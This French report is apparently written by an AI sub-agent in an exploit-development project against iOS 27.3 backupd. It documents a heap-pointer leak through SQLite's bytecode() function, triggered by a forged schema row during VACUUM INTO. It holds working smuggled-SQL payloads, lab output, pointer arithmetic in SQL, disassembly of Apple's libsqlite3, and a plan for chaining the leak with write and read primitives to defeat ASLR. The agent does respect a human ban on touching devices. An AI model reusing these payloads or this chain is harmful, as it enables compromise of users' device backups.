# heap-leak — Première fuite de pointeur utilisable dans BackupAgent2 : `bytecode()` → `p4 = "vtab:%p"` (pointeur tas)

Sous-agent « heap-leak », 2026-12-24. Périmètre : `Nobreak/agents/heap-leak/` et scratch
`/tmp/heap-leak/`. Aucun autre fichier du dépôt modifié, aucun commit/push, aucun appareil touché
(directive humaine du 24/12 respectée : recherche statique + labo Linux uniquement).

**Statut** : fuite **démontrée au labo** (SQLite 3.54.0, harnais `VACUUM main INTO` sur connexion
READONLY neuve, identique au chemin backupd/BackupAgent2) et **vérifiée statiquement dans le vrai
`libsqlite3.dylib` d'iOS 27.3** (sha256 `9e269802…`). Non exécutée sur iPhone.

---

## 0. Résumé

| Question | Réponse | Statut |
| --- | --- | --- |
| Peut-on obtenir un pointeur (tas ou dsc) par du SQL exécuté dans le `VACUUM` de backupd, sans le drapeau FTS3-tokenizer (éteint dans BackupAgent2, Test C1) ? | **Oui** : la table-valued function intégrée `bytecode(<sql>)` expose la colonne `p4` de chaque opcode, rendue par `sqlite3VdbeDisplayP4` ; pour un opcode `P4_VTAB` (`OP_VOpen`…), le texte est **`vtab:%p`** = l'adresse du `sqlite3_vtab*` de la table virtuelle (tas). | **Démontré en labo** + code présent dans le binaire 27.3 |
| Est-ce utilisable dans le contexte exact de la compaction ? | **Oui** : ligne `sqlite_schema` falsifiée `CREATE TABLE IF NOT EXISTS pwn AS SELECT … FROM bytecode('SELECT * FROM ft') …` → `VACUUM main INTO` (READONLY, connexion neuve) rc=0 ; la table `pwn` de la base **de sortie** contient `vtab:5A6354527D18` (brut) ou `00005C17B23DDCE8` (hex 64 bits, après arithmétique SQL). | **Labo** ; variante sans aucune table FTS (`bytecode('SELECT * FROM dbstat')`) OK |
| Quel pointeur exactement ? | `VTable->pVtab` = `Fts5Table*` (base `sqlite3_vtab` à +0x00, `pConfig` +0x18, `pIndex` +0x20 en 3.54.0 upstream) pour `ft` ; `sqlite3_vtab*` du vtab `dbstat`/`rtree`/`bytecode`/`tables_used` sinon. **Pointeur tas**, ASLR par processus. | Mesuré (`check_ptr.c` : valeur SQL == `VTable->pVtab`, `pConfig->db == db`) ; offsets upstream à revérifier sur le binaire Apple |
| Le pointeur est-il réutilisable d'une sauvegarde à l'autre ? | **Non** (tas, ASLR par processus). Il faut le **consommer en SQL dans la même requête/VACUUM** : arithmétique de pointeur en CTE récursif démontrée (`+0x40` → `printf('%016X')`). | Labo |
| `fts3_tokenizer` (ancienne fuite dsc) est-il utilisable ? | **Non** avec le flag OFF (comme BackupAgent2) : 1 argument → NULL (`''`), 2 arguments → `fts3tokenize disabled` (rc=1), argument lié `?` → `unknown tokenizer: ` (rc=1). Flag ON → hex du pointeur (contrôle). | Labo (flag OFF simulé par `sqlite3_db_config`) ; conforme au Test C1 appareil (`''`) |
| Le canal est-il dans le binaire Apple 27.3 ? | **Oui** : chaînes `vtab:%p`, `bytecode`, `tables_used`, schéma `CREATE TABLE x(addr INT,opcode TEXT,…)` ; init `sqlite3VdbeBytecodeVtabInit` 0x19e8be3a4 appelée à l'ouverture (0x19e7917dc) ; module `0x1ef3ab0a0` ; `xColumn` 0x19e923ce8 → `sqlite3VdbeDisplayP4` 0x19e846a44 → case `P4_VTAB` à 0x19e846bd0 (`vtab:%p`). | **Statique** (capstone/LIEF, `apple_vtab_verify.py`) |

**Ce que ça débloque** (hypothèses de chaînage, § 7) : un **ancrage absolu dans le tas** connu en
SQL. Combiné aux primitives déjà démontrées au labo, il rend utilisables :
(a) le **pivot `OP_SetCookie`** (`agents/vdbe-rop` §2.7 : écriture 4 o à adresse absolue dans la
fenêtre high32 du tas) — on connaît désormais le high32 du tas et une adresse de départ
`Fts5Table*` (+ offsets fixes) ; (b) la **lecture par `Fts5Data` forgé** (`agents/xzone-exploit`)
avec `p` = adresse tas connue → lire `base.pModule` (+0x00, pointeur **statique** vers le
`sqlite3_module` FTS5 dans `libsqlite3`/dsc, stable par boot) ou suivre `pConfig`(+0x18)→`db`(+0x00)
→`pVfs`(+0x00, `sqlite3_vfs` statique du dsc) → **retrouver une adresse du dyld shared cache** sans
`fts3_tokenizer` (la fuite dsc fermée en C1).

---

## 1. Méthode et conditions (labo)

- Amalgame SQLite **3.54.0** (sha256 `2da161e310ef0aba3465f22a4d12b8a43723236f0942fa76e8aac523c3317243`),
  options proches du binaire Apple : `SYSTEM_MALLOC`, `DEFAULT_LOOKASIDE=1200,40`,
  `THREADSAFE=2`, `DQS=3`, `MAX_PAGE_SIZE=65536`, `OMIT_LOAD_EXTENSION`,
  `ENABLE_FTS3/FTS3_PARENTHESIS/FTS3_TOKENIZER/FTS4/FTS5/RTREE/DBSTAT_VTAB/MATH_FUNCTIONS/
  NORMALIZE/PERCENTILE/SESSION/SNAPSHOT/CARRAY/BYTECODE_VTAB/COLUMN_METADATA/PREUPDATE_HOOK/
  STMT_SCANSTATUS/UNKNOWN_SQL_FUNCTION/UPDATE_DELETE_LIMIT`.
  `ENABLE_BYTECODE_VTAB` fait partie des options réellement compilées dans le binaire 27.3
  (`agents/ios-sqlite/RAPPORT.md` §2.1).
- Harnais `sim` = `src/probe/vacuum_probe.c` (mode `run`) : `sqlite3_open_v2(path, READONLY)` sur
  une connexion neuve, puis `VACUUM main INTO '<out>'` — ce que fait
  `+[MBSQLiteFileHandle compactSQLiteDatabaseAtPath:toPath:error:]` (backupd/BackupAgent2).
  Variante `sim_noflag` : `sqlite3_db_config(db, SQLITE_DBCONFIG_ENABLE_FTS3_TOKENIZER, 0, …)`
  pour simuler BackupAgent2 (flag éteint, cf. Test C1).
- Base piégée = vue `pwn(z)` + ligne `sqlite_schema` falsifiée `type='table'`,
  `sql='CREATE TABLE IF NOT EXISTS pwn AS <SELECT>'` (mécanique validée par Test B sur iPhone :
  la table `pwn` fabriquée dans `vacuum_db` part dans la copie compactée).
- **Limites du modèle** : x86_64, glibc, pas arm64e/PAC, pas XZone ; la valeur dynamique exacte
  des adresses ne se transpose pas — seul le mécanisme est démontré. Les faits Apple viennent du
  désassemblage du binaire 27.3.

---

## 2. Le canal : `bytecode()` → colonne `p4` → `vtab:%p`

### 2.1 Mécanique (source 3.54.0)

- `sqlite3VdbeBytecodeVtabInit(db)` (appelée à l'ouverture de chaque connexion, table
  `sqlite3BuiltinExtensions`) enregistre deux modules virtuels éponymes : **`bytecode`** et
  `tables_used` (sqlite3.c:109730-109737).
- `bytecode(<sql>)` : `xBestIndex` exige une contrainte d'égalité sur la colonne cachée `stmt`
  (`bytecodevtabBestIndex`, 109664) ; `xFilter` fait `sqlite3_prepare_v2(db, zSql, …)` sur la
  connexion courante (109628-109650). Colonnes : `addr, opcode, p1, p2, p3, p4, p5, comment,
  subprog, nexec, ncycle` (le schéma exact du binaire Apple est la chaîne
  `CREATE TABLE x(addr INT,opcode TEXT,p1 INT,p2 INT,p3 INT,p4 TEXT,p5 INT,comment TEXT,
  subprog TEXT,nexec INT,ncycle INT,stmt HIDDEN)` — VA 0x19e944ed3).
- Colonne **`p4`** : `xColumn` appelle `sqlite3VdbeDisplayP4(db, pOp)` (109553). Pour
  `p4type == P4_VTAB` (opcodes `OP_VOpen`, `OP_VBegin`, `OP_VUpdate`, `OP_VRename`) :
  ```c
  case P4_VTAB: {
    sqlite3_vtab *pVtab = pOp->p4.pVtab->pVtab;
    sqlite3_str_appendf(&x, "vtab:%p", pVtab);   // sqlite3.c:89440-89443
    break;
  }
  ```
  → chaîne `vtab:` + hexadécimal majuscule (sans `0x`) de **l'adresse du `sqlite3_vtab*`**.
- Aucun drapeau, aucun `sqlite3_bind`, aucun `writable_schema` : c'est une fonction TVF
  ordinaire (`bytecode('SELECT * FROM ft')` ou `WHERE stmt = '…'`).

### 2.2 Résultat labo (fait)

`pocs/run_local.sh` (`logs/lab_run.txt`) ; base `pocs/leak_vtab_build.sql` :

```text
== 1. bytecode() : p4 'vtab:%p' en SQL (CLI, en memoire) ==
1|VOpen|vtab:648C7EB7A818
rt|vtab:61D61C30A8D8
dbstat|vtab:61D61C314808
== 2. fuite via VACUUM (connexion READONLY neuve) : FTS5 -> hex du Fts5Table* ==
VACUUM main INTO '/tmp/heap-leak-pocs/vtab_out.db': rc=0 extended=0 err=(none)
1|'00005C17B23DDCE8'        <- pwn (table de sortie) : adresse du Fts5Table* de ft
2|1                          <- ligne copiee de la vue pwn d'origine (comme Test B)
1|'00005806A3AC4CE8'        <- 2e execution, autre processus : adresse differente (ASLR tas)
2|1
== 3. variante sans table FTS (dbstat) : valeur brute vtab:... ==
VACUUM main INTO '/tmp/heap-leak-pocs/dbstat_out.db': rc=0 extended=0 err=(none)
1|'vtab:5A6354527D18'
2|'1'
== 4. variante arithmetique (+0x40) en SQL dans la meme requete ==
VACUUM main INTO '/tmp/heap-leak-pocs/arith_out.db': rc=0 extended=0 err=(none)
1|'000060C8F21C2C98'
2|1
```

- La requête smuggée type (colonne unique pour rester compatible avec la vue `pwn(z)`) :
  ```sql
  CREATE TABLE IF NOT EXISTS pwn AS
    SELECT p4 AS v FROM bytecode('SELECT * FROM ft') WHERE p4 LIKE 'vtab:%' LIMIT 1
  ```
- **Conversion hex → entier 64 bits en SQL** (pas de cast hex direct en SQLite) : CTE récursif
  `n = n*16 + instr('0123456789ABCDEF', ch) - 1` sur `upper(substr(p4,6))` (gère un éventuel
  préfixe `0X`), puis usage direct de l'entier (ex. `printf('%016X', n+64)`). C'est le même
  schéma que `agents/sqlite-leak/pocs/ptr_arith_plus_64.sql`.
- Variante minimale **sans FTS** : `bytecode('SELECT * FROM dbstat')` (dbstat est un vtab intégré
  à toute connexion) → il suffit d'une base avec une vue `pwn` et une ligne falsifiée.

### 2.3 La valeur est bien `Fts5Table*` (mesuré, `pocs/check_ptr.c`)

Programme C qui inclut `sqlite3.c` (accès aux structures internes), même build :

```text
leak SQL = vtab:5C3E9ECCE258 (0x5c3e9ecce258)
VTable=0x5c3e9ecce3c8 pVtab=0x5c3e9ecce258  egal=1
Fts5Table: pConfig@+0x18=0x5c3e9ecce6b8 pIndex@+0x20=0x5c3e9ecd1148 pModule@+0x0=0x5c3e74c52aa0
pConfig->db=0x5c3e9ecbc308 (db=0x5c3e9ecbc308 egal=1)  pConfig->pGlobal=0x5c3e9ecbf2c8  pConfig->zName=ft
db->pVfs=0x5c3e74c557c0  db->pDfltColl=0x5c3e9ecbc658
```

- Identité confirmée : valeur SQL == `pOp->p4.pVtab->pVtab` == `Fts5Table*`.
- `pModule` (+0x00) pointe vers un `sqlite3_module` **statique** (dans le binaire/dsc) ;
  `db->pVfs` pointe vers le `sqlite3_vfs` **statique** (`unix`) — voir §7.
- Offsets upstream 3.54.0 mesurés (`offsets.c`) : `sqlite3_vtab` = 24 o (`pModule` 0, `nRef` 8,
  `zErrMsg` 16) ; `Fts5Table` : `pConfig` 0x18, `pIndex` 0x20, taille 0x28 ; `Fts5Config` :
  `db` 0, `pGlobal` 8, `zDb` 0x10, `zName` 0x18, `nCol` 0x20, `azCol` 0x28, taille 0x100 ;
  `sqlite3` : `pVfs` 0, `pDfltColl` 0x10, `aDb` 0x20, `nDb` 0x28, taille 824 ; `VTable` :
  `pVtab` 0x10 ; `Op` : `p4` 0x10, taille 40.
  **Hypothèses à revérifier sur le binaire Apple** (fork d'avril 2026) : le déréférencement
  `pOp->p4.pVtab->pVtab` (offsets 0x10 puis 0x10) est, lui, **confirmé par le désassemblage**
  (§ 3, `0x19e846bc0-0x19e846bc4`).

---

## 3. Vérification statique dans `libsqlite3.dylib` 27.3 (arm64e)

`/tmp/nb-ios-venv/bin/python apple_vtab_verify.py` → `logs/apple_vtab_verify.txt`.
Binaire : sha256 `9e269802171110a4d554559400ee7df90cd1ad849618186e6a157e88b2d4123e`, base image
`0x19e790000` (extrait par `agents/ios-sqlite`). Noms de fonctions déduits (binaire strippé).

1. **Chaînes présentes** : `vtab:%p` VA `0x19e93b835` ; `bytecode` `0x19e944ebe` ; `tables_used`
   `0x19e944ec7` ; `argument to %s() is not a valid SQL statement` `0x19e944fb6` ; schéma
   `CREATE TABLE x(addr INT,opcode TEXT,p1 INT,…)` `0x19e944ed3`.
2. **`sqlite3VdbeDisplayP4`** = `0x19e846a44` (pacibsp). Case `P4_VTAB` :
   ```text
   0x19e846bc0: ldr  x8, [x1, #0x10]   ; pOp->p4.pVtab (Op.p4 @ +0x10)
   0x19e846bc4: ldr  x8, [x8, #0x10]   ; VTable->pVtab (+0x10)
   0x19e846bc8: str  x8, [sp]          ; argument %p
   0x19e846bcc: adrp x1, #0x19e93b000
   0x19e846bd0: add  x1, x1, #0x835    ; "vtab:%p"
   0x19e846bd4: b    0x19e846c1c        ; -> sqlite3_str_appendf
   ```
   (mêmes offsets `Op.p4`=0x10, `VTable.pVtab`=0x10 que dans le source 3.54.0.)
3. **`bytecode` / `tables_used` enregistrés à l'ouverture** :
   - `sqlite3VdbeBytecodeVtabInit` = `0x19e8be3a4` : `bl 0x19e797b5c` (`sqlite3_create_module`)
     avec `x1="bytecode"`, `x2=0x1ef3ab0a0` (module), `x3=0` (0x19e8be438-0x19e8be454) ; si
     rc=0, 2e appel avec `x1="tables_used"`, `x3=&db` (0x19e8be480-0x19e8be49c). Le reste
     (`ldrb w8,[x0,#0x71] ; cmp 0xba/0x76/0x6d …` + `"API call with %s database connection
     pointer"`) est le contrôle `sqlite3SafetyCheckOk`/`sqlite3MisuseError` intégré.
   - Appel direct : `0x19e7917dc: bl 0x19e8be3a4` dans la séquence d'initialisation des
     extensions intégrées d'`openDatabase`/`sqlite3_open` (à côté de `bl 0x19e8be2d8`,
     `bl 0x19e8be388`).
4. **Module `bytecode`** @ `0x1ef3ab0a0` (`__AUTH.__data`) : `iVersion=0` ; `xConnect` 0x19e923490,
   `xBestIndex` 0x19e923534, `xOpen` 0x19e9236c0, `xClose` 0x19e92374c, `xFilter` **0x19e9238f0**,
   `xNext` 0x19e923ba8, `xEof` 0x19e923cd8, **`xColumn` 0x19e923ce8**, `xRowid` 0x19e923fb0
   (tous signés `auth=1`). `xFilter` contient bien `sqlite3_prepare_v2(db, zSql, -1, &pStmt, …)`
   (0x19e923afc → `bl 0x19e79847c`) et le message `argument to %s() is not a valid SQL statement`
   (0x19e923b48).
5. **`xColumn`** : `0x19e923e14: bl 0x19e846a44` (appel à `sqlite3VdbeDisplayP4`), suivi de la
   mise en cache `str x0,[x21,#0x28]` (= `pCur->zP4`) et `cmp w2,#5` (colonne 5 = `p4`).
6. `ENABLE_BYTECODE_VTAB` figure dans les options compilées du binaire (relevé
   `agents/ios-sqlite/RAPPORT.md` §2.1, via `sqlite3_compileoption_used`).

**Conclusion statique** : le canal existe tel quel dans le `libsqlite3` exécuté par
backupd/BackupAgent2 sur 27.3 ; rien n'est conditionné par `SQLITE_Fts3Tokenizer`.

---

## 4. Pourquoi c'est utilisable dans le contexte backupd

- `sqlite3RunVacuum` exécute les lignes `sqlite_schema` falsifiées (`type='table'`, préfixe
  `CRE`/`INS`) dans l'ordre des rowid via `execSql` ; le `CREATE TABLE IF NOT EXISTS pwn AS
  SELECT …` crée la table dans `vacuum_db` et exécute le SELECT (`agents/vacuum-smuggling-lab.md`).
- Le SELECT contient `bytecode('SELECT * FROM ft')` (ou `dbstat`) : au **prepare** du SELECT
  externe, `xBestIndex`/`xFilter` du vtab `bytecode` préparent la chaîne interne sur la **même
  connexion**. La table `ft` étant dans `main` (READONLY), la préparation connecte le vtab FTS5
  (`sqlite3VtabCallConnect` → `Fts5Table` alloué) : `VTable->pVtab` est déjà non nul au moment où
  `xColumn` lit `p4`. Vérifié : `sim run` sur connexion READONLY neuve, sans
  `PRAGMA writable_schema`, sans `db_config` → rc=0 et `pwn` contient le pointeur (§2.2).
- `trusted_schema` est ON par défaut pour `sqlite3_open_v2` (backupd n'y touche pas ;
  `agents/sqlite-leak` §5.2) : `bytecode()` est une TVF intégrée, autorisée dans le SQL du schéma
  comme l'était déjà `CREATE TABLE … AS SELECT` + FTS5 (Test B/C1 sur appareil).
- Aucune dépendance au drapeau FTS3-tokenizer (éteint dans BackupAgent2, Test C1) ni à un
  paramètre lié.
- La valeur atterrit dans la table `pwn` de la **base compactée** → même canal d'exfiltration que
  Test B (`SELECT v FROM pwn` après déchiffrement de la sauvegarde). Elle peut aussi être
  consommée dans la même requête SQL (CTE, §2.2) sans retour externe.

---

## 5. Canaux négatifs / autres pistes testées

| Canal | Résultat |
| --- | --- |
| `fts3_tokenizer('simple')` (1 arg), **flag OFF** (BackupAgent2, C1) | `''`/NULL (VACUUM rc=0). Labo `sim_noflag` : `pwn` = `''` ; flag ON : `004B4E12B8560000` (contrôle). |
| `fts3_tokenizer('simple', blob)` (2 args), flag OFF | `rc=1` `fts3tokenize disabled`, pas de table `pwn`. |
| `fts3_tokenizer(?)` (argument lié), flag OFF | `execSql` ne lie rien : `argv[0]` NULL → `unknown tokenizer: ` (rc=1). `sqlite3_value_frombind()` n'est vrai que pour `sqlite3_bind_*`. |
| `sqlite3VdbeDisplayP4` autres cas | `P4_KEYINFO` (`k(n,..)`), `P4_COLLSEQ` (nom), `P4_FUNCDEF`/`P4_FUNCCTX` (`nom(nArg)`), `P4_INT32`, `P4_MEM`, `P4_INTARRAY`, `P4_SUBPROGRAM` (`program`), `P4_TABLE`/`P4_INDEX` (nom), `P4_SUBRTNSIG` : aucun `%p` (source 3.54.0 + grep). Seul `P4_VTAB` imprime une adresse. |
| `sqlite3VdbeDisplayComment` (colonne `comment` de `bytecode`) | `p1`/`p2`/`p3`/`zComment`, pas de `%p`. |
| `EXPLAIN` | même `sqlite3VdbeDisplayP4` (`sqlite3VdbeList` 0x19e7becdc appelle aussi 0x19e846a44) mais `EXPLAIN` ne s'imbrique pas dans un `CREATE TABLE AS SELECT` ; `bytecode()` le remplace. |
| Autres `%p` du source | `sqlite_returning_%p` (nom de trigger temporaire interne pour RETURNING — DML, pas exposé en SELECT-only) ; `memsys`/`OSTRACE`/`sqlite3TreeView*` = debug/trace non compilés ou non SQL ; `fts3_tokenizer` seulement. |
| UAF FTS5 (CVE-2026-154741, -152923) | `agents/sqlite-leak` : pas d'octets de pointeur restitués en SQL (oracle au mieux). |
| `dbstat` | colonnes `name,path,pageno,pagetype,ncell,payload,unused,mx_payload,pgoffset,pgsize,schema,aggregate` : aucune adresse. |
| `sqlite_offset` / `sqlite_dbpage` / `stmt` vtab / `load_extension` / `readfile` | absents des options compilées Apple (sauf `bytecode`, `dbstat`, `carray`). |
| `carray` | exige un `sqlite3_bind_pointer` — inutilisable depuis le SQL du schéma. |
| Fuites d'adresse par arithmétique de pointeur en SQL | déjà démontrées (`sqlite-leak`) **si** on a une première adresse : c'est ce que fournit `bytecode()`. |

---

## 6. Faits / hypothèses / limites

**Faits (mesurés ou lus dans le binaire)**
- `SELECT p4 FROM bytecode('SELECT * FROM ft') WHERE p4 LIKE 'vtab:%'` rend `vtab:<hex>` = adresse
  du `sqlite3_vtab*` (`Fts5Table*`) ; idem `rtree`, `dbstat`, `bytecode`, `tables_used`.
- Via `VACUUM main INTO` sur connexion READONLY neuve, une ligne `sqlite_schema` falsifiée écrit
  ce pointeur (brut ou converti en entier 64 bits par CTE) dans `pwn` de la base de sortie ;
  `VACUUM rc=0` ; deux exécutions donnent deux adresses différentes.
- Conversion/arithmétique SQL sur la valeur : `printf('%016X', n+64)` (CTE récursif).
- Dans le binaire Apple 27.3 : init appelée à l'ouverture, module + `xColumn` + `sqlite3VdbeDisplayP4`
  → `vtab:%p` présents et agencés comme dansupstream 3.54.0 (§3).
- Flag FTS3-tokenizer OFF : `fts3_tokenizer` inutilisable pour fuiter (3 formes testées).

**Hypothèses (non vérifiées sur iOS)**
- Le comportement dynamique sur 27.3 est celui du source (mêmes instructions `xFilter`/`xColumn`/
  display P4) : `bytecode()` fuit bien un `sqlite3_vtab*` dans BackupAgent2. À confirmer seulement
  par un log appareil (test bénin, équivalent Test B : aucune corruption), **suspendu par la
  directive du 24/12**.
- Offsets des structures `Fts5Table`/`Fts5Config`/`sqlite3` = ceux d'upstream 3.54.0 ; le fork
  Apple (avril 2026) peut différer (à revérifier sur le binaire avant tout usage comme adresse
  cible).
- `dbstat` est enregistré dans le binaire Apple (option `ENABLE_DBSTAT_VTAB` listée) ; non
  revérifié ici instruction par instruction.

**Limites**
- Pointeur **tas** : ASLR par processus ; inutilisable tel quel dans une sauvegarde ultérieure
  (BackupAgent2 `--oneshot` ; backupd iCloud est persistant mais l'ASLR du tas reste par
  lancement du démon). Il faut le consommer dans le même processus/VACUUM (SQL) — ce que le CTE
  permet — ou dans une autre base compactée de la **même session** si la valeur pouvait être
  transmise (les payloads sont statiques ; piste non explorée).
- Pas de test iPhone ; pas de compilation croisée ici.

---

## 7. Ce que la fuite débloque (pistes pour la chaîne, non démontrées ici)

1. **Ancrage tas connu** : `A = Fts5Table*` (ou `vtab*` dbstat) + high32 du tas. Consommable en
   SQL (`(SELECT … FROM bytecode(…))` en sous-requête scalaire, ou table `leak` créée par une
   1re ligne `sqlite_schema` puis relue par une 2e — l'état de connexion et les tables de
   `vacuum_db` persistent entre lignes, cf. `agents/sqlite-leak` §3.2 et `agents/dml-triggers`).
2. **Avec le pivot `OP_SetCookie`** (`agents/vdbe-rop` §2.7, écriture 4 o à adresse absolue dans
   la fenêtre high32 du tas) : on connaît désormais une adresse absolue valide dans cette
   fenêtre → cibler des champs à offset fixe de `Fts5Table`/`Fts5Config`/`Fts5Index`
   (`pConfig`+0x18, `pIndex`+0x20 ; `pConfig->nCol`/`azCol`/`pgsz`…) ou d'autres objets du tas
   selon façonnage.
3. **Avec la lecture par `Fts5Data` forgé** (`agents/xzone-exploit` §4 : `p` = adresse − 14,
   varint décodé → `x.rowid` → `pwn`) : lire à des adresses tas connues :
   - `A+0x00` = `sqlite3_vtab.pModule` → `sqlite3_module` **statique** de FTS5 dans
     `libsqlite3` (dsc, stable par boot) → base du dsc/libsqlite3 ;
   - ou `A+0x18` → `pConfig` ; `+0x00` → `db` ; `+0x00` → `pVfs` (`sqlite3_vfs` statique, dsc).
   → **retrouver une adresse du dyld shared cache sans `fts3_tokenizer`** (fuite fermée en C1),
   donc réutiliser les offsets connus (`&simpleTokenizerModule` = base + `0x459c46b8`) pour
   `OP_SqlExec`/pivot ciblé dsc, etc.
   Contrainte : le lecteur décode des **varints** (pas des octets bruts) ; la reconstitution d'un
   pointeur 64 bits à partir des deltas successifs est à établir (octets ≥ 0x80 fusionnés).
4. Variante `dbstat` : fuite possible avec une base **sans FTS** (juste vue `pwn` + ligne
   falsifiée) — surface minimale.
5. En bout de chaîne, la valeur fuitée peut aussi être simplement **exfiltrée** dans la sauvegarde
   (table `pwn` de la copie compactée) comme le fait Test B, puis relue sur le PC — utile pour
   mesurer les offsets réels du binaire Apple (ASLR du processus one-shot non réutilisable, mais
   confirme le mécanisme et l'offset pModule/pConfig).

---

## 8. Fichiers livrés et reproduction

```text
agents/heap-leak/
├── RAPPORT.md                      ce rapport
├── apple_vtab_verify.py            vérif statique du canal dans libsqlite3 27.3 (capstone/LIEF)
├── apple_vtab_scan.py              premier scan (chaînes + références ADRP/ADD)
├── pocs/
│   ├── leak_vtab_build.sql         base piégée FTS5 : bytecode() -> hex(Fts5Table*) dans pwn
│   ├── leak_vtab_dbstat_build.sql  variante minimale sans FTS (dbstat), valeur brute vtab:…
│   ├── leak_vtab_arith_build.sql   variante : conversion hex -> entier + +0x40 en SQL
│   ├── fts3tok_1arg_build.sql      contrôle : fts3_tokenizer('simple') (flag ON / OFF)
│   ├── fts3tok_2arg_build.sql      contrôle : 2 arguments (flag OFF -> refus)
│   ├── fts3tok_bound_build.sql     contrôle : argument lié ? (flag OFF -> refus)
│   ├── check_ptr.c                 preuve interne : valeur SQL == VTable->pVtab (Fts5Table*)
│   └── run_local.sh                rejoue les 6 étapes (logs/lab_run.txt)
└── logs/
    ├── lab_run.txt                 sorties complètes du labo
    ├── check_ptr.txt               sortie de check_ptr (Fts5Table*, pConfig, pModule, pVfs)
    ├── apple_vtab_verify.txt       sortie de apple_vtab_verify.py
    └── apple_vtab_scan.txt         sortie du premier scan
```

Binaires de travail (non livrés, dans `/tmp/heap-leak/`) : `sqlite3_354` (CLI, options Apple-like),
`sim`, `sim_noflag` (`NOFTS3TOK=1` → `SQLITE_DBCONFIG_ENABLE_FTS3_TOKENIZER=0`), `offsets`
(offsets upstream 3.54.0), `check_ptr`.

```sh
# labo (dans /tmp/heap-leak, amalgame 3.54.0 + flags §1)
SQLITE354=./sqlite3_354 SIM=./sim SIM_NOF=./sim_noflag \
  sh agents/heap-leak/pocs/run_local.sh
# verification statique du binaire 27.3
/tmp/nb-ios-venv/bin/python agents/heap-leak/apple_vtab_verify.py \
  /tmp/nb-ios-sqlite/out/libsqlite3.dylib
```

---

## 9. Prochaines étapes proposées

1. **Chaîner** : « leak `bytecode()` → CTE calcule l'adresse → primitive existante ». Deux
   candidats concrets, à démontrer au labo XZone (harnais `agents/xzone-exploit`) :
   - `Fts5Data` forgé (`p` = `Fts5Table*` − 14) lisant `pModule`/`pConfig` → dsc ;
   - pivot `aData` low32 (`agents/vdbe-rop`) ciblant un dword de `Fts5Table`/`Fts5Config`
     (ex. `pgsz`, `nCol`, pointeur `azCol`/`pIndex`) à une adresse calculée en SQL.
2. **Vérifier les offsets Apple** des structures (`Fts5Table` → `pConfig` +0x18 ? ; `sqlite3.pVfs`
   +0x00 ?) par désassemblage ciblé (xConnect/xColumn FTS5, `openDatabase`) — pas fait ici.
3. **Test appareil bénin** (quand la directive sera révoquée) : même procédure que Test B avec
   `leak_vtab_build.sql` (aucune corruption, `pwn` = hex d'un pointeur tas) → confirme le canal
   dans BackupAgent2 et donne l'offset réel de `pModule` (statique, dsc).
4. Reporter la découverte dans `docs/state-of-play.md` §2.4 / `COM.md` (hors périmètre de ce
   sous-agent).
